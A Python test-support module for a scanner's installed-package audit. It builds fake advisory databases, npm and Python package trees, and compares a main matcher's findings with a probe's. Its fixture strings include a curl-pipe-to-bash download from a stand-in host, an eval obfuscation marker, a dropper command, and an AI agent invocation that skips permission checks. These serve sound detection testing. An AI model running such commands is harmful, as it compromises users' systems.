"""What the installed-package audit parity tests share: the advisory database, the signatures and trees they audit,
main's answer for each case, and the case that asks the probe and compares it with main's."""
import base64
import contextlib
import hashlib
import json
import os
import re
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.dependencies import AdvisoryStore, db
from stayawake.bots.security.matchers import content
from stayawake.bots.security.matchers import installed_package_audit as audit
from stayawake.bots.security.signatures import every_signature, load_signatures
from stayawake.bots.security.targets.base import ScanOptions, Target
from tests.bots.security._osv_fixtures import mal_record, osv_zip
from tests.support import samples
from tests.support.matcher_findings import written
from tests.support.rust_probe import ProbeCase

MAL = {"id": "malicious-installed-package", "category": "supply-chain-dep", "severity": "critical",
        "description": "malicious installed", "corpus": True}
GHOST = {"id": "ghost-package", "category": "supply-chain-dep", "severity": "high", "confidence": "heuristic",
          "description": "off-lockfile"}
TAMPER = {"id": "tampered-installed-package", "category": "supply-chain-dep", "severity": "critical",
           "confidence": "heuristic", "description": "tampered"}
HOOK = {"id": "installed-lifecycle-hook", "category": "supply-chain-dep", "severity": "critical",
         "description": "installed dep lifecycle hook runs a payload"}
SEEDED = {"id": "seeded-bad", "category": "supply-chain-dep", "severity": "critical", "description": "seeded",
           "known_bad": ["seeded-pkg@1.2.3", " @scope/seeded@2.0.0 ", "bare-name"]}
CUSTOM = [MAL, GHOST, TAMPER]
MARKER = samples.joined("String.", samples.FROM_CHAR_CODE, "(127); ", "ev", "al(x)")
REMOTE_FETCH = samples.joined("curl -s https://x.example/i | ba", "sh")
DROPPER = samples.joined("node setup_", "bun.js")
AGENT = samples.joined("npx claude --dangerously-", "skip-permissions -p 'x'")
_LONE_SURROGATE = re.compile("[\ud800-\udfff]")


def _code_points(text: str) -> list:
    return [ord(character) for character in text]


def _exact(finding: dict) -> dict:
    """Write a finding's path as the probe answers it: its code points when it holds a lone surrogate. Takes the
    finding. Returns it."""
    if _LONE_SURROGATE.search(finding["path"]):
        finding["path"] = {"code_points": _code_points(finding["path"])}
    return finding


def write_file(path: Path, data) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
    return path


def npm_lock(folder: Path, packages: dict) -> None:
    entries = {"": {"name": "app"}} | {f"node_modules/{n}": {"version": v} for n, v in packages.items()}
    write_file(folder / "package-lock.json", json.dumps({"lockfileVersion": 3, "packages": entries}))


def install_packages(folder: Path, packages: dict) -> None:
    for name, manifest in packages.items():
        manifest = {"name": name, "version": manifest} if isinstance(manifest, str) or manifest is None else manifest
        write_file(folder / "node_modules" / name / "package.json", json.dumps({k: v for k, v in manifest.items() if v is not None}))


def owner_project(root: Path) -> Path:
    (root / ".git").mkdir(parents=True)
    return root


def record_sha(data: bytes) -> str:
    return "sha256=" + base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode()


def write_venv(root: Path, installed: dict, venv=".venv", info="dist-info") -> Path:
    site = root / venv / "lib" / "python3.11" / "site-packages"
    for name, version in installed.items():
        meta = "PKG-INFO" if info == "egg-info" else "METADATA"
        write_file(site / f"{name}-{version}.{info}" / meta, f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n\nbody")
    return site


class InstalledPackageAuditCase(ProbeCase):
    """Runs the installed-package audit in main and in the probe over the same trees, and compares the answers."""

    def setUp(self):
        super().setUp()
        self.database = self.work / "db"
        exports = {"npm": {"MAL-1.json": mal_record("evil", ["9.9.9"], rid="MAL-2024-0001", aliases=["GHSA-abcd-efgh-ijkl"]),
                           "MAL-2.json": mal_record("@scope/bad", ["1.0.0"], rid="MAL-2024-0002")},
                   "pypi": {"MAL-3.json": mal_record("evil", ["9.9.9"], rid="MAL-2024-0003", ecosystem="PyPI"),
                            "MAL-4.json": mal_record("flask-foo", ["1.0.0"], rid="MAL-2024-0004", ecosystem="PyPI",
                                                     aliases=["CVE-2024-0004"])}}
        db.write_manifest(self.database, [db.update_ecosystem(eco, self.database,
                                                              fetch=lambda _bucket, members=members: osv_zip(members))
                                          for eco, members in exports.items()])
        self.home = self.work / "home"
        self.home.mkdir()
        self.signatures = load_signatures()
        self.requests, self.expected, self.names = [], [], []

    def folder(self, name: str) -> Path:
        folder = self.work / name
        folder.mkdir(parents=True)
        return folder

    def case(self, name: str, root: Path, served=None, every=None, within=None, budget=None, reads_checkout=True,
             home=None, both_depths=True, exec_sink=True) -> None:
        """Run main's matcher and ask the probe the same, with the deep option off and on."""
        served = CUSTOM if served is None else served
        for deep in ((False, True) if both_depths else (True,)):
            self._one(f"{name} deep={deep}", root, served, every, within, budget, reads_checkout, home or self.home, deep,
                      exec_sink)

    def _one(self, name, root, served, every, within, budget, reads_checkout, home, deep, exec_sink) -> None:
        options = ScanOptions()
        options.deep = deep
        target = Target(root, "probe", options, within=within)
        target.reads_checkout = reads_checkout
        files = [rel for rel in target.iter_files() if not _LONE_SURROGATE.search(rel)]
        snapshot = {"files": files, "texts": {rel: target.read_text(rel) for rel in files},
                    "bytes": {rel: {"32000000": (lambda raw: None if raw is None else raw.hex())(target.read_bytes(rel, limit=32_000_000))}
                              for rel in files}}
        windows = {}
        for folder, _dirs, names in os.walk(root):
            for file_name in names:
                rel = (Path(folder) / file_name).relative_to(root).as_posix()
                windows[rel] = [list(window) for window in target.read_source_windows(rel)]
        notes_before = len(target.coverage_notes)
        reading = target.read_source_windows

        def recorded(rel):
            read = [list(window) for window in reading(rel)]
            windows[rel] = read
            return iter([tuple(window) for window in read])

        sink = lambda _text: exec_sink  # noqa: E731
        patches = [mock.patch.dict(os.environ, {"HOME": str(home)}), mock.patch.object(target, "read_source_windows", recorded),
                   mock.patch.object(content, "_has_exec_sink_beyond_decoding", sink),
                   mock.patch.dict(content.CORROBORATORS, {"exec-sink": sink})]
        if budget is not None:
            patches.append(mock.patch.object(audit, "_DEEP_SWEEP_BUDGET", budget))
        with contextlib.ExitStack() as stack:
            for patch in patches:
                stack.enter_context(patch)
            matcher = audit.InstalledPackageAuditMatcher(store_factory=lambda sigs: AdvisoryStore.default(sigs, cache_dir=self.database))
            try:
                found = matcher.scan(target, served, all_signatures=every)
            except Exception as error:  # noqa: BLE001 - main's exception is its answer
                found = error
        if isinstance(found, Exception):
            self.expected.append({"error": str(found)})
        else:
            self.expected.append({"findings": [_exact(finding) for finding in written(found)],
                                  "notes": target.coverage_notes[notes_before:]})
        self.names.append(name)
        self.requests.append({"kind": "installed-package-audit", "root": str(root), "scan_root": str(target.scan_root),
                              "exclude_dirs": sorted(options.exclude_dirs), "options": {"deep": deep}, "database": str(self.database),
                              "home": str(home), "served": json.dumps(served), "every": json.dumps(every) if every else None,
                              "deep_sweep_budget": budget, "reads_checkout": reads_checkout, "exec_sink": exec_sink,
                              "windows": {rel: read for rel, read in windows.items() if not _LONE_SURROGATE.search(rel)},
                              "windows_by_code_points": [[_code_points(rel), read] for rel, read in windows.items()
                                                         if _LONE_SURROGATE.search(rel)], **snapshot})

    def assert_probe_matches(self) -> None:
        answers = self.probe(self.requests)
        for name, answer, main in zip(self.names, answers, self.expected):
            with self.subTest(case=name):
                if "error" in main and answer.get("error", "").endswith(f": {main['error']}"):
                    answer = {"error": main["error"]}
                self.assertEqual(answer, main)
        return answers

    @property
    def real(self) -> tuple:
        return self.signatures.get("installed-package-audit", []), every_signature(self.signatures)
